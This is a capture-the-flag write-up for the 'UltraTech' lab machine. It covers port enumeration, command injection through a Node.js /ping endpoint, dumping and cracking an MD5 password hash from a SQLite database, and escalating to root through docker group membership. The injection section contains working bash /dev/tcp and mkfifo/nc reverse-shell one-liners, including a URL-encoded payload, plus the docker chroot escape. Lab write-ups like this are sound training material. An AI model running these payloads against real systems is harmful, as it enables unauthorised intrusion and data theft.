## Scenario

> *~UltraTech~*  
> 
> This room is inspired from real-life vulnerabilities and misconfigurations I encountered during security assessments.  
> If you get stuck at some point, take some time to keep enumerating.
> 
> **Your Mission**
> 
> You have been contracted by UltraTech to pentest their infrastructure.  
> It is a grey-box kind of assessment, the only information you have  
> is the company's name and their server's IP address.  
> 
> Good luck and more importantly, have fun!  

Access via: `10.114.147.247`

## Enumeration

This looked like a semi-guided CTF: the task questions at each stage clearly pointed toward the intended path. I decided to work through it blind rather than lean on them as hints, and only checked back against them afterwards to see what had already been answered along the way.
### Port and Service Scanning

I started with a full TCP port sweep to avoid missing anything on a non-default port.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.147.247 -p- -T4
[sudo] password for —REDACTED—:
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-29 17:38 +0200
Nmap scan report for 10.114.147.247
Host is up (0.035s latency).
Not shown: 65531 closed tcp ports (reset)
PORT      STATE SERVICE
21/tcp    open  ftp
22/tcp    open  ssh
8081/tcp  open  blackice-icecap
31331/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 18.83 seconds
```

Four ports came back: FTP, SSH, and two web ports, one of them clearly non-standard (31331). I followed up with a version and script scan against just those four.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.147.247 -p21,22,8081,31331 -sV -sC
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-29 17:38 +0200
Nmap scan report for 10.114.147.247
Host is up (0.035s latency).

PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.5
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 58:d4:57:a6:c5:8b:47:7b:c3:68:90:3a:44:34:03:e9 (RSA)
|   256 d2:2f:31:b1:03:23:f4:58:6b:e4:36:b4:92:e6:2b:75 (ECDSA)
|_  256 31:f4:47:46:64:32:0c:7d:e8:a4:09:80:c4:ee:87:f2 (ED25519)
8081/tcp  open  http    Node.js Express framework
|_http-cors: HEAD GET POST PUT DELETE PATCH
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
31331/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: UltraTech - The best of technology (AI, FinTech, Big Data)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.18 seconds
```

This settled four of the enumeration questions in one go: port 8081 is fronted by a Node.js Express app, port 31331 is the non-standard web port, it's served by Apache, and the `Apache/2.4.41 (Ubuntu)` server header together with the Linux CPE points to Ubuntu as the distribution.

#### Question — Which software is using the port 8081?

**Answer:** `—REDACTED—`

#### Question — Which other non-standard port is used?

**Answer:** `—REDACTED—`

#### Question — Which software using this port?

**Answer:** `—REDACTED—`

#### Question — Which GNU/Linux distribution seems to be used?

**Answer:** `—REDACTED—`

### Web Enumeration — Port 31331

I let Burp spider both sites in the background while I browsed them by hand, starting with 31331.

![UltraTech company homepage served on port 31331.](./img/ultratech-web-31331-homepage.png)

I checked `robots.txt` and it pointed at a sitemap.

![robots.txt on port 31331 pointing to /utech_sitemap.txt.](./img/ultratech-web-robots-txt.png)

![Sitemap listing /index.html, /what.html and /partners.html.](./img/ultratech-web-sitemap.png)

That sitemap listed three pages I hadn't found by browsing alone. `/partners.html` turned out to be a login portal.

![Private Partners Area login form at /partners.html.](./img/ultratech-web-partners-login.png)

`/what.html` was an unfinished page with placeholder text.

![Unfinished /what.html page with TODO placeholder text.](./img/ultratech-web-what-page.png)

Nothing in the page sources stood out beyond this. Once Burp had finished spidering, its history showed a wider set of requests than I'd made manually, including an email address and the login form's parameter names.

![Burp history of requests to port 31331.](./img/ultratech-burp-history-31331.png)

![Burp history entries showing the login and password parameters and an email address.](./img/ultratech-burp-history-login-params-email.png)

The `ultratech@yopmail.com` hit suggested that address had turned up somewhere in the page content, picked up by Burp's crawler even though I hadn't spotted it myself.

### Web Enumeration — Port 8081

Browsing port 8081 directly just returned a version banner.

![Port 8081 root returning the UltraTech API version banner.](./img/ultratech-api-version-banner.png)

Trying `robots.txt` the same way I had on 31331 gave an error instead of a file, which was itself a useful signal: this is an Express app, not Apache, so it doesn't serve one by default. I ran feroxbuster against it to find its actual routes.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ feroxbuster -u 'http://10.114.147.247:8081/' -w /usr/share/wordlists/dirb/common.txt --no-state

 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.14.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.114.147.247:8081/
 🚩  In-Scope Url          │ 10.114.147.247
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/wordlists/dirb/common.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.14.0
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET       10l       15w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET        1l        3w       20c http://10.114.147.247:8081/
200      GET        1l        8w       39c http://10.114.147.247:8081/auth
500      GET       10l       61w     1094c http://10.114.147.247:8081/ping
[####################] - 4s      4614/4614    0s      found:3       errors:0
[####################] - 4s      4614/4614    1279/s  http://10.114.147.247:8081/
```

I re-ran it against a much bigger wordlist (`/usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt` in place of the first one) to be thorough, and it only turned up case-variant duplicates of the same two routes, confirming there was nothing else to find with a wordlist approach. Visiting `/auth` and `/ping` by hand showed each was expecting parameters I hadn't supplied yet.

![The /auth route asking for a login and a password.](./img/ultratech-api-auth-missing-params.png)

![The /ping route returning a TypeError stack trace when called without parameters.](./img/ultratech-api-ping-error.png)

Burp's history for this host matched the feroxbuster result: only the root, `/auth` and `/ping` ever got a response, and a later `ping?ip=` request with a checkmark in the Params column is where I'd started testing the endpoint directly.

![Burp history of requests to the root, /auth and /ping on port 8081.](./img/ultratech-burp-history-8081.png)

So the API exposes three paths in total, but only two of them, `/auth` and `/ping`, take input and do anything beyond the bare root banner.

#### Question — The software using the port 8081 is a REST api, how many of its routes are used by the web application?

**Answer:** `—REDACTED—`

## Exploitation

### Command Injection via /ping

`/ping` looked like it was shelling out to the system `ping` binary with an `ip` parameter, so I tried it with a loopback address first.

```shell
http://10.114.147.247:8081/ping?ip=127.0.0.1

PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data. 64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.045 ms --- 127.0.0.1 ping statistics --- 1 packets transmitted, 1 received, 0% packet loss, time 0ms rtt min/avg/max/mdev = 0.045/0.045/0.045/0.000 ms
```

![Ping output returned by /ping for the loopback address.](./img/ultratech-ping-loopback.png)

That worked as expected, so I tried chaining a second command onto it with a URL-encoded newline (`%0A`).

```shell
http://10.114.147.247:8081/ping?ip=127.0.0.1%0Aid

PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data. 64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.046 ms --- 127.0.0.1 ping statistics --- 1 packets transmitted, 1 received, 0% packet loss, time 0ms rtt min/avg/max/mdev = 0.046/0.046/0.046/0.000 ms uid=1002(www) gid=1002(www) groups=1002(www)
```

The `id` output came back appended to the ping result, confirming command injection as `www`. 

![Injected id command output appended to the ping result, showing the www user.](./img/ultratech-ping-injection-id.png)

I switched to viewing the response via `view-source:` from here on, since it renders the output with its line breaks intact instead of as one run-on line.

```shell
view-source:http://10.114.147.247:8081/ping?ip=127.0.0.1%0Awhich+bash

PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.045 ms

--- 127.0.0.1 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.045/0.045/0.045/0.000 ms
/bin/bash
```

![view-source output of the injected which bash command returning /bin/bash.](./img/ultratech-ping-which-bash.png)

The command confirms a `bash` interpreter is available on the target, which I could use for a proper interactive shell.

I set up a listener and tried a standard bash reverse-shell one-liner, URL-encoded so it could sit safely inside the `ip` parameter.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 1234
listening on [any] 1234 ...
```

```shell
bash -c 'bash -i >& /dev/tcp/—REDACTED—/1234 0>&1'
```

I URL-encoded that payload and sent it through Burp, chained after the loopback address with `%0A` as before:

```shell
view-source:http://10.114.147.247:8081/ping?ip=127.0.0.1%0A%62%61%73%68%20%2d%63%20%27%62%61%73%68%20%2d%69%20%3e%26%20%2f%64%65%76%2f%74%63%70%2f—REDACTED—%2f%31%32%33%34%20%30%3e%26%31%27
```

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [—REDACTED—] from (UNKNOWN) [10.114.147.247] 39720
bash: cannot set terminal process group (1510): Inappropriate ioctl for device
bash: no job control in this shell
www@ip-10-114-147-247:~/api$ exit
```

The connection came in, but the shell exited immediately on its own, and a second attempt behaved the same way. I also tried the named-pipe variant as a fallback:

```shell
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc —REDACTED— 1234 >/tmp/f
```

That one didn't connect at all. There was some mechanism in place that was shutting this down, so I supposed that this wasn't the intended route. I moved instead to enumerating the filesystem directly through the injection point.

### Extracting the SQLite Database

```shell
view-source:http://10.114.147.247:8081/ping?ip=127.0.0.1%0Als

PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.047 ms

--- 127.0.0.1 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.047/0.047/0.047/0.000 ms
1
index.js
node_modules
package.json
package-lock.json
start.sh
—REDACTED—
```

The working directory held a SQLite database file. SQLite files need no credentials to read once you have them, so I planned to pull it down and inspect it offline.

```shell
view-source:http://10.114.147.247:8081/ping?ip=127.0.0.1%0Awhich%20python3

PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.038 ms

--- 127.0.0.1 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.038/0.038/0.038/0.000 ms
/usr/bin/python3
```

With Python confirmed, I started a temporary web server on the target through the same injection point.

```shell
view-source:http://10.114.147.247:8081/ping?ip=127.0.0.1%0Apython3%20-m%20http.server%208080
```

The request hung in the browser, which suggested the command was working. That was enough to go and pull the database file from the new port.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ wget http://10.114.147.247:8080/—REDACTED— -O —REDACTED—
--2026-11-29 18:47:31--  http://10.114.147.247:8080/—REDACTED—
Connecting to 10.114.147.247:8080... connected.
HTTP request sent, awaiting response... 200 OK
Length: 8192 (8.0K) [application/octet-stream]
Saving to: ‘—REDACTED—’

—REDACTED—               100%[==============================================>]   8.00K  --.-KB/s    in 0s

2026-11-29 18:47:32 (853 MB/s) - ‘—REDACTED—’ saved [8192/8192]
```

#### Question — There is a database lying around, what is its filename?

**Answer:** `—REDACTED—`

### Cracking the Password Hash

Dumped the credentials.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sqlite3 —REDACTED—
SQLite version 3.54.1 2026-10-16 14:45:20
Enter ".help" for usage hints.
SQLite-3.54 —REDACTED—-> .databases
main: /home/—REDACTED—/—REDACTED— r/w
SQLite-3.54 —REDACTED—-> .tables
users
SQLite-3.54 —REDACTED—-> .schema users
CREATE TABLE users (
            login Varchar,
            password Varchar,
            type Int
        );
SQLite-3.54 —REDACTED—-> SELECT * FROM users;
╭───────┬──────────────────────────────────┬──────╮
│ login │             password             │ type │
╞═══════╪══════════════════════════════════╪══════╡
│ admin │ 0d0ea5111e3c1def594c1684e3b9be84 │    0 │
│ r00t  │ —REDACTED— │    0
```

#### Question — What is the first user's password hash?

**Answer:** `—REDACTED—`

I identified the hash type before trying to crack it.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hashid -m —REDACTED—
Analyzing '—REDACTED—'
[+] MD2
[+] MD5 [Hashcat Mode: 0]
[+] MD4 [Hashcat Mode: 900]
[+] Double MD5 [Hashcat Mode: 2600]
[+] LM [Hashcat Mode: 3000]
[+] RIPEMD-128
[+] Haval-128
[+] Tiger-128
[+] Skein-256(128)
[+] Skein-512(128)
[+] Lotus Notes/Domino 5 [Hashcat Mode: 8600]
[+] Skype [Hashcat Mode: 23]
[+] Snefru-128
[+] NTLM [Hashcat Mode: 1000]
[+] Domain Cached Credentials [Hashcat Mode: 1100]
[+] Domain Cached Credentials 2 [Hashcat Mode: 2100]
[+] DNSSEC(NSEC3) [Hashcat Mode: 8300]
[+] RAdmin v2.x [Hashcat Mode: 9900]
```

MD5 was the obvious candidate given the length and format, so I ran it against rockyou. 

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hashcat -a 0 -m 0 —REDACTED— /usr/share/wordlists/rockyou.txt
hashcat (v8.0.0) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-AMD Ryzen 7 7800X3D 8-Core Processor, 1891/3847 MB (1923 MB allocatable), 4MCU

—SNIP—

—REDACTED—:—REDACTED—

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 0 (MD5)
Hash.Target......: —REDACTED—
Time.Started.....: Sun Nov 29 18:55:46 2026 (2 secs)
Time.Estimated...: Sun Nov 29 18:55:48 2026 (0 secs)
—SNIP—
```

This successfully cracked the hash, handing me the credentials for `r00t`.

#### Question — What is the password associated with this hash?

**Answer:** `—REDACTED—`

## Privilege Escalation

### Logging In as r00t

With `r00t:—REDACTED—` in hand, I tried SSH directly.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ ssh r00t@10.114.147.247
—SNIP—

r00t@ip-10-114-147-247:~$
```

It worked. 

### Docker Group Privilege Escalation

There was no shell history and nothing notable in the environment. I checked sudo rights next. 

```shell
r00t@ip-10-114-147-247:~$ sudo -l
[sudo] password for r00t:
Sorry, user r00t may not run sudo on ip-10-114-147-247.
```

`r00t` cannot use `sudo` at all. Checked group membership next.

```shell
r00t@ip-10-114-147-247:~$ id
uid=1001(r00t) gid=1001(r00t) groups=1001(r00t),116(docker)
```

This showed `r00t` is in the `docker` group. I checked GTFOBins to see whether I could abuse this for privilege escalation. 

![GTFOBins docker page showing the shell escape commands.](./img/ultratech-gtfobins-docker.png)

Indeed I can.

I adjusted the listed one-liner to use the `bash` image instead of `alpine`, and ran it, landing me in `root`. 

```shell
r00t@ip-10-114-147-247:~$ docker run -v /:/mnt --rm -it bash chroot /mnt /bin/sh
# whoami
root
```

**Breakdown:**

- `docker run` creates and starts a new container
- `-v /:/mnt` bind-mounts the host's root filesystem into the container at `/mnt`
- `--rm` removes the container automatically once it exits
- `-it` attaches an interactive terminal to the container
- `bash` is the image used to create the container
- `chroot /mnt /bin/sh` changes the container's apparent root to the mounted host filesystem and starts a shell inside it, so commands run as though directly on the host

The command abuses membership of the `docker` group to mount the host's entire filesystem inside a disposable container and `chroot` into it, which gives a root shell on the underlying host.

### Retrieving the Root SSH Key

With a root shell, I went looking for the SSH key pair for the final question. 

```shell
# cd /root/.ssh
# ls
authorized_keys  id_rsa  id_rsa.pub
# cat id_rsa
-----BEGIN RSA PRIVATE KEY-----
—REDACTED—
-----END RSA PRIVATE KEY-----
```

#### Question — What are the first 9 characters of the root user's private SSH key?

**Answer:** `—REDACTED—`